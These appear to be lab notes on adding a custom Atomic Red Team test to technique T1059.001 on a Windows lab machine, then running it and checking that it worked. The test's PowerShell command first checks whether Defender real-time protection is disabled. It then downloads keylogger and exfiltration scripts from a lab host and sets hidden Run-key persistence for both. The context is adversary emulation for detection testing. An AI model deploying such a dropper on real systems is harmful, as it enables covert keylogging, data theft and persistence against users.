There are 22 tests in T1059.001
https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1059.001/T1059.001.md
![85bab13e4f63db44b36932c5d74b041e.png](../../_resources/85bab13e4f63db44b36932c5d74b041e.png)

If we want to add new technique as test no 23.
![478eb6f9997977c5b24b9e37868a46e7.png](../../_resources/478eb6f9997977c5b24b9e37868a46e7.png)
 and copy test 22 as a template for our new code at the bottom

```
 - name: Run Dropper.ps1 code from attack scenario3
  auto_generated_guid: 4099086c-1470-4223-8085-8186e1ed5948
  description: |
    Automate the commandline of dropper.ps1 code which downloads files form our Parrot machine and execute them
  supported_platforms:
  - windows
  executor:
    command:
      if (Get-MpComputerStatus | Where-Object{$_.RealTimeProtectionEnabled -like 'False'}) {
        Invoke-WebRequest -URI http://192.168.234.137:8000/Keylogger.ps1 -OutFile c:\Windows\temp\Keylogger.ps1;
        Invoke-WebRequest -URI http://192.168.234.137:8000/exfil.ps1 -OutFile c:\Windows\temp\Exfil.ps1;
        REG ADD "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /V "KeyLogger" /t REG_SZ /F /D "powershell.exe -WindowStyle Hidden -File C:\Windows\Temp\Keylogger.ps1"
        REG ADD "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /V "Exfil" /t REG_SZ /F /D "powershell.exe -WindowStyle Hidden -File C:\Windows\Temp\Exfil.ps1"
      }
    name: powershell
```
Then run again
`Invoke-AtomicTest T1059.001-23`
![e1956ca909ed81e4f0167eeeeda2d1c2.png](../../_resources/e1956ca909ed81e4f0167eeeeda2d1c2.png)
Confirm that code executed sucessfully: go Parrot VM and the script has been download successfully.